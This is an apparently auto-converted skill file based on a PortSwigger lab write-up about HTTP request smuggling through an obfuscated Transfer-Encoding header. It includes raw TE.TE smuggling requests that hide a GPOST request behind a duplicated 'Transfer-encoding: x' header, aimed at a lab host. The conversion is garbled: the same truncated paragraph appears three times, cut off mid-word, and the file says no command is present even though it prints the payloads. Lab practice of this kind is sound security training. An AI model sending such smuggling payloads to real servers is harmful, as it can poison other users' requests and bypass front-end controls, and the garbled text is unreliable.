---
id: challenge-http-request-smuggling-obfuscating-the-te-header-9afb26
name: HTTP request smuggling, obfuscating the TE header
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, obfuscating the TE header! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [http request smuggling obfuscating the te header, general, unknown, http, request, smuggling, obfuscating, header]
tools: [burpsuite]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-a4cc850538df
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HTTP request smuggling, obfuscating the TE header

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-a4cc850538df.json` (`TECH-DE53503258C61AFC`)
**Source validation:** `imported`

## When to use

- HTTP request smuggling, obfuscating the TE header
- general
- Unknown

## Steps

### 1. Exploitation

Home page: Burp Suite HTTP history: We can send this request to Burp Suite's Repeater and try to smuggle a GPOST method request: To do so, change the request method to POST: Then, we can add a header called Transfer-Encoding: After that, we can try to smuggle a TE.CL (Front-end uses Transfer-Encoding, back-end uses Content-Length) request: Hmm... HTTP status 500 Internal Server Error. Maybe both front-end and back-end uses Transfer-Encoding header (TE.TE)? To test this, we can obfuscate the Tran Documented artifact: POST / HTTP/1.1 Host: 0a2d00ff037899c8c17fc88600cc00e5.web-security-academy.net Content-Type: application/x-www-form-urlencoded Content-Length: 4 Transfer-Encoding: chunked 65 GPOST / HTTP/1.1 Content-Type: application/x-www-form-urlencoded Content-Length: 20 smuggled=yes 0

### 2. Exploitation (command 2)

Home page: Burp Suite HTTP history: We can send this request to Burp Suite's Repeater and try to smuggle a GPOST method request: To do so, change the request method to POST: Then, we can add a header called Transfer-Encoding: After that, we can try to smuggle a TE.CL (Front-end uses Transfer-Encoding, back-end uses Content-Length) request: Hmm... HTTP status 500 Internal Server Error. Maybe both front-end and back-end uses Transfer-Encoding header (TE.TE)? To test this, we can obfuscate the Tran Documented artifact: Transfer-Encoding: chunked Transfer-encoding: x

### 3. Exploitation (command 3)

Home page: Burp Suite HTTP history: We can send this request to Burp Suite's Repeater and try to smuggle a GPOST method request: To do so, change the request method to POST: Then, we can add a header called Transfer-Encoding: After that, we can try to smuggle a TE.CL (Front-end uses Transfer-Encoding, back-end uses Content-Length) request: Hmm... HTTP status 500 Internal Server Error. Maybe both front-end and back-end uses Transfer-Encoding header (TE.TE)? To test this, we can obfuscate the Tran Documented artifact: POST / HTTP/1.1 Host: 0a2d00ff037899c8c17fc88600cc00e5.web-security-academy.net Content-Type: application/x-www-form-urlencoded Content-Length: 4 Transfer-Encoding: chunked Transfer-encoding: x 65 GPOST / HTTP/1.1 Content-Type: application/x-www-form-urlencoded Content-Length: 20 smuggled=yes 0

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
